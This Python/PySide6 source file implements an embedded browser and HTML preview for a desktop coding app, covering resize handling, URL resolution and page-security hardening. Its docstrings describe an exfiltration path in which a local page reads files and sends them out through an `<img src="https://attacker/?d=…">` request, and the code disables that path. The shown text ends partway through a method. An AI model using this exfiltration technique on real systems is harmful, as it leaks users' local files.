"""Lazy embedded browser, with navigation and a quiet new-page surface."""
from pathlib import Path
import re

from PySide6.QtCore import QEvent, QObject, QPoint, QRect, Qt, QTimer, QUrl
from PySide6.QtGui import QDesktopServices, QKeySequence, QShortcut, QPainter, QPixmap
from PySide6.QtWidgets import (
    QApplication, QFileDialog, QHBoxLayout, QLabel, QLineEdit,
    QProgressBar, QPushButton, QStackedWidget, QVBoxLayout, QWidget,
)

from codepulse.desktop.theme import desktop_theme as theme
from codepulse.desktop.theme.desktop_menu import rounded_menu
from codepulse.desktop.theme.desktop_typography import set_ui_height

# 启动期预热的隐藏视图（含 profile）。首次创建 QWebEngineView/Profile 会同步
# 加载 QtWebEngine 资源并拉起浏览器与渲染子进程——主窗口已经显示后再做这件事，
# 毛玻璃窗口会被 DWM 重合成，用户看到整窗闪一下。把初始化挪到启动画面期间，
# 首次打开网址就只剩常规加载。全局引用防止视图被垃圾回收。
_prewarmed = None


def _web_attribute(settings_cls, name):
    """取 WebAttribute 枚举成员；Qt6 换过命名空间（类上 / 内嵌 WebAttribute）。"""
    enum = getattr(settings_cls, "WebAttribute", settings_cls)
    return getattr(enum, name, None)


def javascript_allowed_for(url) -> bool:
    """`file://` 页面不给脚本执行权；http 预览照常。

    抽成独立函数是为了让"哪类页面禁脚本"这件事能被直接断言，而不是埋在
    `load()` 的分支里。
    """
    try:
        return not url.isLocalFile()
    except AttributeError:
        return True


def apply_page_security(page, *, javascript=True):
    """收紧内嵌页面的本地内容权限。

    QtWebEngine 的默认值是 `LocalContentCanAccessFileUrls=true`，也就是
    `file://` 页面可以用 XHR/fetch 读同一台机器上的其它本地文件；而
    `<img src="https://attacker/?d=…">` 这类子资源请求不受该开关限制，于是
    "读本地文件 → 拼进图片 URL"就是一条完整的外发路径。预览的 HTML 可能来自
    模型生成、也可能来自项目里下载的不可信文件，因此这三项一律关掉：

    * `LocalContentCanAccessFileUrls=False` —— 本地页面不得再读其它本地文件
    * `LocalContentCanAccessRemoteUrls=False` —— 本地页面不得跨到远程源
    * `JavascriptCanOpenWindows=False` —— 页面不能自开新窗口（`newWindowRequested`
      另有处理，这里是第二道）

    `javascript=False` 只用在 `file://` 回退上：静态服务起不来时，纯 HTML/CSS
    仍然可看，但脚本连"读文件"的入口都没有。模块脚本在 `file://` 下本来就被
    Chromium 丢弃，禁掉不损失可用性。
    """
    try:
        from PySide6.QtWebEngineCore import QWebEngineSettings
    except ImportError:
        return
    settings = page.settings()
    for name, enabled in (
        ("LocalContentCanAccessFileUrls", False),
        ("LocalContentCanAccessRemoteUrls", False),
        ("JavascriptCanOpenWindows", False),
        ("JavascriptEnabled", bool(javascript)),
    ):
        attribute = _web_attribute(QWebEngineSettings, name)
        if attribute is not None:
            settings.setAttribute(attribute, enabled)


def prewarm_web_engine():
    """预建 Chromium 视图；动画启动在交棒后调用，极简启动卡期间同步调用。

    建一个隐藏视图加载 about:blank 即可触发子进程创建；信号连接留给
    `_ensure_view` 收养时再做，预热阶段不依赖任何工作区状态。组件未安装时
    静默跳过。
    """
    global _prewarmed
    if _prewarmed is not None:
        return
    try:
        from PySide6.QtWebEngineWidgets import QWebEngineView
        from PySide6.QtWebEngineCore import QWebEnginePage, QWebEngineProfile
    except ImportError:
        return
    view = QWebEngineView()
    profile = QWebEngineProfile(view)
    page = QWebEnginePage(profile, view)
    apply_page_security(page)
    view.setPage(page)
    view.page().setBackgroundColor(theme.token_color('canvas'))
    view.load(QUrl('about:blank'))
    _prewarmed = view


def take_prewarmed_view():
    global _prewarmed
    view, _prewarmed = _prewarmed, None
    return view


def discard_prewarmed_view():
    """浏览器从未用过就关窗时，把预热视图删掉，让 Chromium 进程随之退出。"""
    global _prewarmed
    if _prewarmed is not None:
        view, _prewarmed = _prewarmed, None
        view.deleteLater()


def release_opaque_backdrop(view):
    """撤掉 Chromium 委托控件的「这一个矩形我自己画满」声明。

    `QWebEngineView` 里面那层 `QQuickWidget`（渲染委托）带
    `WA_OpaquePaintEvent`。Qt 因此认定它盖住的地方不需要别人动手：父控件
    **连一次 paintEvent 都收不到**（实测子控件重绘时，清掉这一位父控件收到
    1 次全矩形重绘，留着就是 0 次）。于是「视图活着时先在整块矩形上铺实心
    canvas」这条兜底从来没被执行过 —— 用例里的替身控件不是不透明的，所以
    测试绿、真机还是漏。

    真机上漏出来的就是这一条：拖宽右栏时 Chromium 的合成帧比控件窄几十
    毫秒，多出来的竖条既没有页面、也没有铺底，直接透到工作台的壁纸玻璃上
    （"壁纸从页面右侧被拉出来一竖条"）。撤掉这一位之后，透明区域下面就是
    父控件铺的 canvas。属性只在创建时置位，实测 resize / reload 后不会被
    重新设上。
    """
    for child in view.findChildren(QWidget):
        if child.testAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent):
            child.setAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent, False)


class LiveResizeFrame(QWidget):
    """拖动改宽的那几帧里，盖在 Chromium 上的一张"最后画面"。

    为什么需要：`QWebEngineView` 的画面由渲染进程合成，控件几何改了之后要
    等它自己再出一帧（真机几十到上百毫秒）。这段空窗里控件区域是空的——
    父控件铺的底会显出来，看上去就是"面板填不满、露出一块空白"。而 60Hz
    的指针每 16ms 就要一次新尺寸，Chromium 的合成永远追不上，逐帧真改宽
    必然踩到这个空窗。

    这里改成"一次抓图 + 每帧贴图"：拖动开始时抓一张屏幕像素，之后每帧只做
    一次位图绘制。面板宽度、标签栏、代码页仍然逐帧真排——被冻住的只有
    Chromium 那一块画面，几何停稳或松手就换回真实渲染。

    **贴图不缩放**。早先的版本是 `drawPixmap(self.rect(), pixmap)`，把那张
    截图线性拉伸到新宽度；结果同一张画面同时"变大 + 变糊"，右侧栏里的网页
    看上去就是在变形（2026-11-18 反馈）。现在按原尺寸贴在左上角：面板变宽
    时右边补一条 canvas，变窄时右边被裁掉——内容可能"被盖住"，但永远不会
    被拉扁拉长，和真浏览器在改宽时的表现一致。
    """

    def __init__(self, parent):
        super().__init__(parent)
        self.setObjectName('workspaceLiveFrame')
        self.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        self.setAttribute(Qt.WidgetAttribute.WA_NoSystemBackground, True)
        # 自己画满整块：这层存在的意义就是"下面不许透出任何东西"。
        self.setAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent, True)
        self._pixmap = QPixmap()
        self.hide()

    def set_frame(self, pixmap):
        self._pixmap = pixmap
        self.update()

    def paintEvent(self, event):
        with QPainter(self) as painter:
            painter.fillRect(event.rect(), theme.token_color('canvas'))
            if not self._pixmap.isNull():
                # 只对齐左上角、不缩放：`_pixmap` 带着抓图那一刻的 dpr，
                # `drawPixmap(QPoint, …)` 画出来就是它原本的逻辑尺寸。
                painter.setRenderHint(QPainter.RenderHint.SmoothPixmapTransform, True)
                painter.drawPixmap(QPoint(0, 0), self._pixmap)


def screen_snapshot(widget):
    """抓一块**屏幕**像素：Chromium 的合成层不在 `QWidget.grab()` 里。

    抓取区域吃逻辑像素（返回值是物理像素，带 DPR；实测 400 逻辑 px → 600 物理 px），
    与 `QScreen.grabWindow` 的既有用法一致。窗口不在屏幕上（最小化、离屏平台、
    有一部分拖到屏幕外、抓屏被系统拒绝）时返回 None——调用方据此退回"逐帧真
    改宽 + 铺底色"，而不是拿一张缺角的图去糊住页面。
    """
    if widget is None or widget.width() <= 0 or widget.height() <= 0:
        return None
    screen = widget.screen()
    if screen is None:
        return None
    origin = widget.mapToGlobal(QPoint(0, 0))
    area = QRect(origin, widget.size())
    # 只有整块都在屏幕里才抓：缺出去的部分 grabWindow 会给黑块，糊上去比不糊更糟。
    if not screen.geometry().contains(area):
        return None
    # 0 号窗口的抓取吃**屏幕内**坐标（Windows / X11），多显示器下要减掉屏幕原点。
    local = area.translated(-screen.geometry().topLeft())
    shot = screen.grabWindow(0, local.x(), local.y(), local.width(), local.height())
    if shot.isNull() or shot.width() <= 0 or shot.height() <= 0:
        return None
    # 按实际倍数标好 dpr：150% 缩放屏上抓回来的是物理像素，不标就会被二次插值糊掉。
    shot.setDevicePixelRatio(shot.width() / widget.width())
    return shot


class ChromiumFreeze(QObject):
    """挂在持有 `QWebEngineView` 的容器上：只盖住拖动开头那一小段空窗。

    拖动一开始 Chromium 还没出过新尺寸的帧，那 1~2 帧里既没页面也没底；这张
    替身就是补这一段。之后**必须**尽快交还给真渲染：页面要跟着宽度重排，钉在
    起点的那张旧图会被裁掉一半，看起来就是"页面不跟手"（2026-11-18 录屏，与
    WorkBuddy 同一个页面对比）。所以两个出口都很短：几何停稳 `SETTLE_MS`，
    或者连续拖动时 `HAND_BACK_MS` 兜底，松手照旧立即 `end()`。
    """

    # 指针停多久之后把真实渲染换回来。Chromium 出帧是几十到上百毫秒，这里
    # 留一点余量，又短到"停下来看一眼"时感觉不到延迟。
    SETTLE_MS = 90
    # 一次拖动里冻结时长的硬上限。**必须短**：连续拖动时指针一直在动、
    # 停稳判断永远不会触发，冻久了就是"页面被钉在起点、被裁掉一半"——比
    # 拖动中右边补一条底色难看得多（2026-11-18 录屏对比 WorkBuddy）。
    # 现在的语义是"只盖住拖动开头那一两帧的空窗"，之后交给 Chromium 自己追。
    HAND_BACK_MS = 150

    def __init__(self, owner, view):
        """`view` 是取视图的回调——页面可能还没开始加载，视图也是懒建的。"""
        super().__init__(owner)
        self._owner = owner
        self._view = view
        self._frame = None
        # 只有真的冻过才还原：提示页（视图本来就藏着）不能被"还原"成弹出来。
        self._active = False
        self._settle = QTimer(self)
        self._settle.setSingleShot(True)
        self._settle.timeout.connect(self._hand_back)
        self._cap = QTimer(self)
        self._cap.setSingleShot(True)
        self._cap.timeout.connect(self._hand_back)

    @property
    def frame(self):
        return self._frame

    def begin(self):
        view = self._view()
        if view is None or not view.isVisible():
            return False
        pixmap = screen_snapshot(view)
        if pixmap is None:
            return False
        frame = self._frame
        if frame is None:
            frame = self._frame = LiveResizeFrame(self._owner)
        frame.set_frame(pixmap)
        frame.setGeometry(self._owner.rect())
        frame.show()
        # 只把替身**盖在**上面，不藏视图：`hide()` 会让 Chromium 停掉这个控件
        # 的合成（后台节流），放回来时要等渲染进程恢复出图——真机上就是松手后
        # 页面还停在旧样子、也不重排（2026-11-18 录屏：右栏网页像被放大裁掉）。
        # 视图一直可见，它就会照常按新宽度重排，替身一撤就是对的。
        frame.raise_()
        self._active = True
        self._owner.installEventFilter(self)
        self._settle.start(self.SETTLE_MS)
        self._cap.start(self.HAND_BACK_MS)
        return True

    def _hand_back(self):
        """把真实渲染露出来。拖动还在继续也只是"不再盖"，不重新抓图。"""
        self.end()

    def end(self):
        if not self._active:
            return
        self._active = False
        self._settle.stop()
        self._cap.stop()
        self._owner.removeEventFilter(self)
        self._hide_frame()

    def _hide_frame(self):
        frame = self._frame
        if frame is not None and frame.isVisible():
            frame.hide()

    def eventFilter(self, watched, event):
        if watched is not self._owner:
            return False
        kind = event.type()
        if kind == QEvent.Type.Resize:
            self.follow()
        elif kind == QEvent.Type.Hide:
            # 面板被收起/切走：别把视图留在隐藏态，下一次显示会是一块空白。
            # 在 eventFilter 里拆过滤器不安全，推到事件循环下一轮。
            QTimer.singleShot(0, self.end)
        return False

    def follow(self):
        """容器尺寸变了：替身跟着铺满，别在边上留一条没盖住的。"""
        frame = self._frame
        if frame is not None and frame.isVisible():
            frame.setGeometry(self._owner.rect())
        if self._active:
            # 每帧重排都重新计时：只有真的停下来才交接给 Chromium。
            self._settle.start(self.SETTLE_MS)


def local_file_path(raw, root):
    """链接指向的本机文件；不是磁盘上的文件就返回 None。

    和 `browser_url` 用同一套判定顺序（本地绝对路径先于 URL scheme，Windows
    盘符不能当协议），但只回答一个问题：这是不是一块打开就能读的文件。网页、
    搜索词、目录一律 None —— 那些仍旧归浏览器。

    为什么需要这个分流：本地 txt/json/md 交给 Chromium 之后，JSON 由它自己的
    查看器接管，会在地址栏下面插一条自带样式的「Pretty-print」工具条和白底
    内容区，跟工作面的底色、字体、行号全部接不上；同一批文件走 `TAB_FILE`
    才是统一的等宽高亮视图。
    """
    text = str(raw).strip().strip('"')
    if not text:
        return None
    if re.match(r'^file:', text, re.I):
        try:
            path = Path(QUrl(text).toLocalFile())
        except (TypeError, ValueError):
            return None
        try:
            # `file://` 也要看磁盘：聊天里的文件名链接是渲染那一刻解析成绝对
            # 地址的，点到之前文件可能已经被移走。不检查的话工作面会开一个
            # 空标签，而不是在状态栏说"文件已移动或删除"。
            return path if path.is_absolute() and path.is_file() else None
        except OSError:
            return None
    if re.match(r'^[a-z][a-z\d+.-]*://', text, re.I):
        return None
    path = Path(text).expanduser()
    if not (path.is_absolute() or re.match(r'^[A-Za-z]:[\\/]', text)):
        path = Path(root or '.') / path
    try:
        return path if path.is_file() else None
    except OSError:
        # 权限、坏符号链接、超长路径：当作"不是可打开的文件"，让浏览器去报错。
        return None


def browser_url(raw, root):
    """Resolve local paths before URL schemes (including Windows drive letters)."""
    text = raw.strip().strip('"')
    if not text:
        return QUrl()
    path = Path(text).expanduser()
    if path.is_absolute() or re.match(r'^[A-Za-z]:[\\/]', text):
        return QUrl.fromLocalFile(str(path.resolve()))
    if (Path(root) / path).is_file():
        return QUrl.fromLocalFile(str((Path(root) / path).resolve()))
    if re.match(r'^(https?|file)://', text, re.I):
        return QUrl(text)
    if re.match(r'^[a-z][a-z\d+.-]*:', text, re.I) and not re.match(r'^localhost:\d+', text):
        raise ValueError('支持 http、https 和本地文件地址')
    if not re.search(r'\s', text) and ('.' in text or text.startswith('localhost')):
        return QUrl.fromUserInput(('http://' if text.startswith(('localhost', '127.')) else 'https://') + text)
    return QUrl('https://www.google.com/search?q=' + bytes(QUrl.toPercentEncoding(text)).decode())


class BrowserPages(QStackedWidget):
    """页面区：网页页在前面时自己就是一层实心 canvas。

    配合 `release_opaque_backdrop`：撤掉渲染委托的不透明声明后，Qt 会把
    「最近的不透明祖先」之下整条链重画一遍，而那正好是 Chromium 每一帧的
    频率（视频、canvas 动画）。把实心底铺在这一层，重画链就到此为止 ——
    每帧只多一次整块 `fillRect`，不用再让 FileWorkspace 去采一次壁纸。

    空状态页（输入网址的提示）要保持工作台的壁纸玻璃，所以只有真正的网页页
    在前面时才置位 `WA_OpaquePaintEvent`：置位而不画会留下上一帧的残影。
    """

    def __init__(self, parent=None):
        super().__init__(parent)
        self._solid = False

    def set_solid(self, solid):
        solid = bool(solid)
        if solid == self._solid:
            return
        self._solid = solid
        self.setAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent, solid)
        self.update()

    def paintEvent(self, event):
        if self._solid:
            with QPainter(self) as painter:
                painter.fillRect(event.rect(), theme.token_color('canvas'))
            return
        super().paintEvent(event)


class HtmlPreview(QWidget):
    """`.html` 文件标签页的「预览」：交给真正的 Chromium 渲染。

    `DocumentPreview`（QTextDocument）只贴静态文字：canvas、`<script>`、模块脚本、
    外链样式全都不执行。单文件网页产物（Three.js 小场景、交互 demo）在那边就是
    一片纯黑或纯白的空页——用户双击产物卡片，看到的是空面板，以为文件坏了。

    这里复用右侧浏览器同一套 `QWebEngineView`：页面由本机静态服务提供、页面里的
    JS 照常跑；独立 `QWebEngineProfile`，不与「浏览器」标签页共享 cookie 与历史。
    「代码」标签页仍然显示源码，两个视图并存互不影响。
    """

    def __init__(self, parent=None):
        super().__init__(parent)
        self.setObjectName('workspaceHtmlPreview')
        self.view = None
        self.profile = None
        self.path = None
        self._requested = QUrl()
        self.freeze = ChromiumFreeze(self, lambda: self.view)
        layout = QVBoxLayout(self)
        layout.setContentsMargins(0, 0, 0, 0)
        layout.setSpacing(0)
        self.hint = QLabel()
        self.hint.setObjectName('workspaceHtmlPreviewHint')
        self.hint.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.hint.setWordWrap(True)
        self.hint.setTextFormat(Qt.TextFormat.PlainText)
        self.hint.setTextInteractionFlags(Qt.TextInteractionFlag.TextSelectableByMouse)
        theme.style_widget(self.hint, 'QLabel { background:transparent; border:0; color:@muted;'
                                       ' padding:24px; font-size:13px; }')
        self.hint.hide()
        layout.addWidget(self.hint, 1)

    def _ensure_view(self):
        if self.view is not None:
            return self.view
        try:
            from PySide6.QtWebEngineWidgets import QWebEngineView
            from PySide6.QtWebEngineCore import QWebEnginePage, QWebEngineProfile
        except ImportError:
            self._message('浏览器组件未安装，无法渲染此页面；可切到「代码」查看源码。')
            return None
        view = QWebEngineView(self)
        self.profile = QWebEngineProfile(view)
        page = QWebEnginePage(self.profile, view)
        apply_page_security(page)
        view.setPage(page)
        # 必须先撤掉委托的不透明声明，否则下面 paintEvent 里的铺底不会被执行。
        release_opaque_backdrop(view)
        view.loadFinished.connect(self._load_finished)
        self.view = view
        self.layout().addWidget(view, 1)
        self.sync_theme()
        self._sync_backdrop()
        return view

    def load(self, path):
        """把文件交给 Chromium；同一视图复用，切文件只是换地址。"""
        self.path = Path(path)
        view = self._ensure_view()
        if view is None:
            return False
        self._requested = self.page_url(self.path, root=getattr(self, 'root', None))
        # 静态服务起不来时才走 file://：这类页面不给脚本执行权，避免它读本机
        # 其它文件再拼进 `<img src=https://…>` 外发。纯 HTML/CSS 照旧可见。
        apply_page_security(view.page(), javascript=javascript_allowed_for(self._requested))
        self.hint.hide()
        view.show()
        self._sync_backdrop()
        view.setUrl(self._requested)
        return True

    @staticmethod
    def page_url(path, root=None):
        """页面地址：本机静态服务优先，`file://` 只是退化路线。

        `file://` 页面在 Chromium 里是不透明源，页内 `<script type="module">`
        的外链导入会被直接丢掉——Three.js 这类单文件产物打开后只剩 HUD，画布
        停在默认 300×150、时间码永远 00:00（实测导入的模块资源根本没有发起
        请求）。同一个目录改由本机 HTTP 提供，模块脚本、`fetch`、相对路径资源
        都按正常网页处理，地址也与 agent 用 `start_preview` 探活的那条一致。

        与 `StartPreview` 的 sandbox 校验同口径（2026-11-17 审计 P2-10）：
        传入 root 时入口目录必须在项目根之内，静态服务才把整个目录暴露给
        页面脚本；之外的路径退回 file://（无脚本），不为它起无鉴权服务。
        root 为 None 保持旧行为（直接调用方，无项目上下文）。
        """
        path = Path(path)
        inside = True
        if root is not None:
            try:
                inside = path.resolve().is_relative_to(Path(root).resolve())
            except OSError:
                inside = False
        if inside:
            try:
                from codepulse.tool.static_preview import previews
                return QUrl(previews.start(path)['url'])
            except Exception:
                # 组件缺失、端口被占、探活失败：退回 file://，纯静态页面照旧能看。
                pass
        return QUrl.fromLocalFile(str(path))

    def stop(self):
        """离开标签页时停掉页面里的动画循环，别让它在后台继续烧 CPU。"""
        if self.view is not None:
            self.view.stop()

    def theme_live_surface(self):
        """Chromium 里的动画（Three.js / canvas / requestAnimationFrame）不受主题影响，
        也不该被主题切换的旧帧遮罩盖住——只要视图可见就算活跃画面。"""
        return self.view is not None and self.view.isVisible()

    def paintEvent(self, event):
        # 拖拽改宽面板时 Chromium 的合成帧跟不上：视口里还没渲染到的那条区域
        # 是**透明**的，会一路漏到 FileWorkspace 的壁纸玻璃上——亮色的海天壁纸
        # 从页面右侧被"拉"出来一竖条（2026-11-14 录屏）。视图活着时先在自己
        # 的整个矩形上铺一层实心 canvas：正常渲染时它被视口完全盖住、一个
        # 像素都看不见，只有滞后条显出来，颜色与页面底色一致。
        #
        # 这段只在 `release_opaque_backdrop` 撤掉委托的不透明声明之后才会被
        # 调用；否则 Qt 认为视口自己画满，父控件连 paintEvent 都收不到。
        if self.view is not None and self.view.isVisible():
            with QPainter(self) as painter:
                painter.fillRect(event.rect(), theme.token_color('canvas'))
        super().paintEvent(event)

    def showEvent(self, event):
        super().showEvent(event)
        self._sync_backdrop()

    def begin_live_resize(self):
        """分隔条拖动开始：把 Chromium 冻成一张位图（理由见 `LiveResizeFrame`）。"""
        return self.freeze.begin()

    def end_live_resize(self):
        self.freeze.end()

    def _sync_backdrop(self):
        """视图可见时本控件整块由自己画满，重画链到此为止（理由见 BrowserPages）。"""
        opaque = self.view is not None and self.view.isVisible()
        if self.testAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent) != opaque:
            self.setAttribute(Qt.WidgetAttribute.WA_OpaquePaintEvent, opaque)

    def theme_live_rect(self):
        """只把 Chromium 视口挖出来：上面的「预览」提示和留白属于 chrome，
        必须继续被旧帧盖着，否则切主题时它们会先一步变白。"""
        return self.view

    def sync_theme(self):
        if self.view is not None:
            self.view.page().setBackgroundColor(theme.token_color('canvas'))

    def _message(self, text):
        self.hint.setText(text)
        self.hint.show()
        if self.view is not None:
            self.view.hide()
        # 提示页要保持工作台的壁纸玻璃：撤掉实心底。
        self._sync_backdrop()

    def _load_finished(self, ok):
        if ok or self.view is None or not self.isVisible():
            return
        # 被新的 load() 顶掉时 Chromium 也会发一次失败；此时地址已经是新页面、
        # 或者新页面正在加载，都不是"渲染失败"，别弹假的错误。
        if self.view.url() != self._requested or self.view.page().isLoading():
            return
        self._message(f'无法渲染此页面：{self.path}\n可切到「代码」查看源码。')


class WorkspaceBrowser(QWidget):
    def __init__(self, owner):
        super().__init__()
        self.owner = owner
        self.root = Path(owner.host.project)
        self.view = None
        self._loading = False
        self._preview_request = None
        self._preview_started = False
        self._preview_timer = QTimer(self)
        self._preview_timer.setSingleShot(True)
        self._preview_timer.timeout.connect(lambda: self._cancel_preview(
            'preview_timeout', '右侧页面加载超时，请核实前端服务是否已启动。'))
        self.setObjectName('workspaceBrowser')
        self.setAcceptDrops(True)
        layout = QVBoxLayout(self)
        layout.setContentsMargins(0, 0, 0, 0)
        layout.setSpacing(0)
        bar = QWidget()
        bar.setObjectName('workspaceBrowserBar')
        head = QHBoxLayout(bar)
        head.setContentsMargins(18, 6, 18, 6)
        head.setSpacing(10)
        self.back_button = owner._tool('back', '后退 (Alt+←)', self.back, head)
        self.forward_button = owner._tool('forward', '前进 (Alt+→)', self.forward, head)
        self.back_button.setEnabled(False)
        self.forward_button.setEnabled(False)
        self.url = QLineEdit()
        self.url.setObjectName('workspaceBrowserUrl')
        self.url.setPlaceholderText('搜索或输入网址')
        self.url.setAccessibleName('搜索或输入网址')
        self.url.setMinimumWidth(40)
        set_ui_height(self.url, 30)
        self.url.returnPressed.connect(self.open_location)
        head.addWidget(self.url, 1)
        self.reload_button = owner._tool('refresh', '刷新 (Ctrl+R)', self.reload, head)
        self.menu_button = owner._tool('more', '浏览器菜单', self.show_menu, head)
        layout.addWidget(bar)
        self.pages = BrowserPages()
        self.pages.currentChanged.connect(self._sync_backdrop)
        layout.addWidget(self.pages, 1)
        # 拖动改宽时的替身盖在页面区上（工具行不盖：它本来就跟得上）。
        self.freeze = ChromiumFreeze(self.pages, lambda: self.view)
        # Overlay loading progress instead of inserting/removing layout height:
        # resizing a live Chromium viewport twice causes a visible first-load jump.
        self.progress = QProgressBar(self.pages)
        self.progress.setObjectName('workspaceBrowserProgress')
        self.progress.setFixedHeight(2)
        self.progress.setTextVisible(False)
        self.progress.setAttribute(Qt.WidgetAttribute.WA_TransparentForMouseEvents, True)
        self.progress.hide()
        self.pages.installEventFilter(self)
        self.empty = QWidget()
        column = QVBoxLayout(self.empty)
        column.setContentsMargins(24, 24, 24, 24)
        column.setSpacing(24)
        column.addStretch(1)
        self.mark = QLabel()
        self.mark.setAlignment(Qt.AlignmentFlag.AlignCenter)
        column.addWidget(self.mark)
        self.hint = QLabel('输入网址，或打开对话中的链接')
        self.hint.setObjectName('workspaceBrowserHint')
        self.hint.setAlignment(Qt.AlignmentFlag.AlignCenter)
        self.hint.setWordWrap(True)
        column.addWidget(self.hint)
        self.retry = QPushButton('重新加载')
        self.retry.setObjectName('workspaceBrowserAction')
        self.retry.clicked.connect(self.reload)
        self.retry.hide()
        column.addWidget(self.retry, 0, Qt.AlignmentFlag.AlignHCenter)
        column.addStretch(1)
        self.pages.addWidget(self.empty)
        for sequence, callback in [('Ctrl+L', self.setFocus_url), ('Alt+Left', self.back),
                                   ('Alt+Right', self.forward), ('Ctrl+R', self.reload)]:
            shortcut = QShortcut(QKeySequence(sequence), self, activated=callback)
            shortcut.setContext(Qt.ShortcutContext.WidgetWithChildrenShortcut)
        self.sync_theme()
        # Adopt the startup view while its final top-level window is still
        # hidden. Reparenting it on the first click can rebuild its compositor
        # surface after the desktop is visible, defeating startup prewarming.
        if _prewarmed is not None:
            self._ensure_view()

    def _sync_backdrop(self, *_):
        """网页页在前面时把 pages 变成实心底；空状态页保持工作台的壁纸玻璃。"""
        self.pages.set_solid(self.view is not None and self.pages.currentWidget() is self.view)

    def begin_live_resize(self):
        """分隔条拖动开始：冻住网页画面（理由见 `LiveResizeFrame`）。"""
        return self.freeze.begin()

    def end_live_resize(self):
        self.freeze.end()

    def eventFilter(self, watched, event):
        if watched is self.pages and event.type() == QEvent.Type.Resize:
            self.progress.setGeometry(0, 0, self.pages.width(), 2)
        return super().eventFilter(watched, event)

    def paintEvent(self, event):
        # 真正兜住滞后条的是 `BrowserPages` 那层实心底：`pages` 一旦置位
        # `WA_OpaquePaintEvent`，Qt 就不会再让本控件在它下面重绘，这里的铺底
        # 只作为第二道网（离屏渲染/像素用例仍走这条路径）。
        # 与 HtmlPreview.paintEvent 同一问题：「浏览器」标签上拖拽面板时
        # Chromium 的滞后条是透明的，会露出壁纸。只在视口是当前页时铺实心
        # canvas，且只铺 pages 区域——地址栏那一条仍保持壁纸玻璃。
        if (self.view is not None and self.view.isVisible()
                and self.pages.currentWidget() is self.view):
            with QPainter(self) as painter:
                painter.fillRect(event.rect() & self.pages.geometry(),
                                 theme.token_color('canvas'))
        super().paintEvent(event)

    def sync_theme(self):
        from codepulse.desktop.workspace.desktop_workspace import icon_pixmap
        self.mark.setPixmap(icon_pixmap('browser_empty', theme.token('muted'), self.devicePixelRatioF(), 56))
        self.pages.update()
        if self.view is not None:
            self.view.page().setBackgroundColor(theme.token_color('canvas'))

    def theme_live_surface(self):
        """浏览器标签上的页面（视频站、Three.js demo）切主题时同样不能被冻住。"""
        return self.view is not None and self.pages.currentWidget() is self.view and self.view.isVisible()

    def theme_live_rect(self):
        """洞只挖页面本身：地址栏、工具栏、进度条都留在旧帧下面。"""
        return self.view if self.pages.currentWidget() is self.view else None

    def _ensure_view(self):
        if self.view is not None:
            return True
        view = take_prewarmed_view()
        if view is not None:
            # 启动期预热过的视图：收养过来直接用，Chromium 已经活着。
            self.profile = view.page().profile()
            view.setParent(self)
        else:
            try:
                from PySide6.QtWebEngineWidgets import QWebEngineView
                from PySide6.QtWebEngineCore import QWebEnginePage, QWebEngineProfile
            except ImportError:
                self.hint.setText('浏览器组件未安装，请安装项目依赖后重启。')
                return False
            self.view = QWebEngineView(self)
            # A private profile isolates conversation browsing from system cookies.
            self.profile = QWebEngineProfile(self)
            page = QWebEnginePage(self.profile, self.view)
            apply_page_security(page)
            self.view.setPage(page)
            view = self.view
        self.view = view
        # 预热视图可能是在收紧设置之前建的；收养后统一再应用一次。
        apply_page_security(self.view.page())
        # 撤掉渲染委托的不透明声明：否则下面 pages 的实心底和本控件的铺底
        # 都不会被 Qt 执行，拖宽面板时仍会漏出壁纸（见该函数注释）。
        release_opaque_backdrop(self.view)
        self.view.page().newWindowRequested.connect(lambda request: request.openIn(self.view.page()))
        self.profile.downloadRequested.connect(self._download)
        self.view.urlChanged.connect(self._url_changed)
        self.view.titleChanged.connect(self._title_changed)
        self.view.loadStarted.connect(self._load_started)
        self.view.loadProgress.connect(self.progress.setValue)
        self.view.loadFinished.connect(self._load_finished)
        self.view.page().loadingChanged.connect(self._preview_loading_changed)
        self.pages.addWidget(self.view)
        self.sync_theme()
        self._sync_backdrop()
        return True

    def sync_project(self, root):
        self._cancel_preview('preview_scope_changed', '工作区已切换，原预览请求已结束。')
        self.root = Path(root)
        if self.view is not None:
            self.view.stop()
            self.view.history().clear()
            self.view.setUrl(QUrl('about:blank'))
        self.url.clear()
        self.hint.setText('输入网址，或打开对话中的链接')
        self.retry.hide()
        self.pages.setCurrentWidget(self.empty)

    def set_location(self, location):
        self.url.setText(str(location))
        self._show_location_head()

    def _show_location_head(self):
        """程序写入地址后，把可见区拨回开头。

        `QLineEdit.setText` 会把光标挪到末尾，可见区也就跟着滚到尾部：面板
        一窄、地址一长，地址栏里只剩 `…t_5307_17947333849` 这种碎片，连在
        哪个站都看不出来（2026-11-18 用户截图：同一个链接在宽面板里好好的，
        窄了就只剩半截）。这里只动显示、不动内容。

        这条路径上的写入都是**程序性**的（点链接、跳转完回填最终地址），不
        是用户正在敲字，所以不再按焦点分档——按焦点分档会在"面板一打开就
        把焦点交给地址栏"的那种情形下静默失效，正好漏掉要修的这一种。
        """
        if not self.url.text():
            return
        if self.url.cursorPosition():
            self.url.setCursorPosition(0)
        self.url.deselect()

    def setFocus_url(self):
        self.url.setFocus()
        self.url.selectAll()

    def open_path(self, path):
        self.set_location(path)
        self.open_location()

    def open_location(self):
        self._cancel_preview('preview_navigation_changed', '浏览器地址已被手动切换，请核对当前页面。')
        try:
            target = browser_url(self.url.text(), self.root)
        except ValueError as exc:
            self.owner.host._set_status(str(exc))
            return
        if target.isEmpty() or not self._ensure_view():
            return
        self.pages.setCurrentWidget(self.view)
        # file:// 导航与 HtmlPreview 同一口径（2026-11-17 审计 P2-11）：本地页面
        # 不给脚本执行权，否则对话里的 markdown 链接 `file:///...` 一经点击，
        # 页内脚本就能加载远程子资源把本地内容外带。
        apply_page_security(self.view.page(), javascript=javascript_allowed_for(target))
        self.view.load(target)

    def open_preview(self, request):
        from codepulse.tool.preview import preview_url
        if request.future.done():
            return
        try:
            target = QUrl(preview_url({'url': request.url}))
        except ValueError as exc:
            request.reject('invalid_arguments', str(exc))
            return
        self._cancel_preview('preview_superseded', '预览已被新的打开请求替代。')
        if not self._ensure_view():
            request.reject('preview_unavailable', '内嵌浏览器组件不可用，未打开独立浏览器。')
            return
        self.view.stop()
        self._preview_request = request
        self._preview_started = False
